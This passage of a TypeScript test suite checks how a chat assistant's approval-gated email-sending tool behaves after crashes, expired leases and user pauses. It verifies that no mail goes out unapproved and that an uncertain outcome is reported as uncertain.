      (row?.approvals as object[]).map((one) => ({ ...one, status: "approved", decidedAt: new Date().toISOString(), startedAt: startedAt.toISOString() }));
    // As a crash leaves it: begun, no result, and a lease that ran out.
    await change(reply.id, { approvals: begun(new Date(Date.now() - 120_000)), status: "working", runId: randomUUID(), leaseExpiresAt: new Date(0) });
    const done = await ended(reply.id);
    assert.equal(done.status, "finished");
    assert.equal(done.approvals[0].outcome, "failed");
    assert.match(told(), /not known whether this was done/);
    assert.equal(did("GMAIL_SEND_EMAIL").length, 0);
  });

  it("asks again when a server died before it had asked", async () => {
    await connect("gmail");
    const reply = await say("Mail priya@example.com that I am late", send());
    await change(reply.id, { approvals: null, status: "working", runId: randomUUID(), leaseExpiresAt: new Date(0) });
    const next = await until(reply.id, ({ status, approvals }) => status === "waiting" && approvals?.length === 1);
    assert.equal(asked.length, 1, "the model is not asked for it again");
    await decide(next, "approve");
    assert.equal(did("GMAIL_SEND_EMAIL").length, 1);
  });

  it("notes how it went when the user pauses in the middle", async () => {
    await connect("gmail");
    const reply = await say("Mail priya@example.com that I am late", send());
    let finish = () => {};
    composio.answer = ({ tool }, response: ServerResponse) => {
      if (tool !== "GMAIL_SEND_EMAIL") return false;
      finish = () => {
        response.writeHead(200, { "content-type": "application/json" });
        response.end(JSON.stringify({ data: { id: "sent" }, successful: true, error: null, log_id: "l" }));
      };
      return true;
    };
    await answer(reply, "approve");
    for (let tries = 0; tries < 100 && did("GMAIL_SEND_EMAIL").length === 0; tries++) await delay(25);
    const running = await read(reply.id);
    assert.deepEqual([running.steps[0].status, running.approvals[0].outcome], ["running", "running"]);
    assert.equal((await ask("POST", `/chat/replies/${reply.id}/pause`, {})).body.reply.status, "paused");
    finish();
    await until(reply.id, ({ approvals }) => approvals[0].outcome === "done");
    await ask("POST", `/chat/replies/${reply.id}/resume`, {});
    const done = await ended(reply.id);
    assert.equal(done.status, "finished");
    assert.match(told(), /"status":"sent"/);
    assert.equal(did("GMAIL_SEND_EMAIL").length, 1);
  });
});
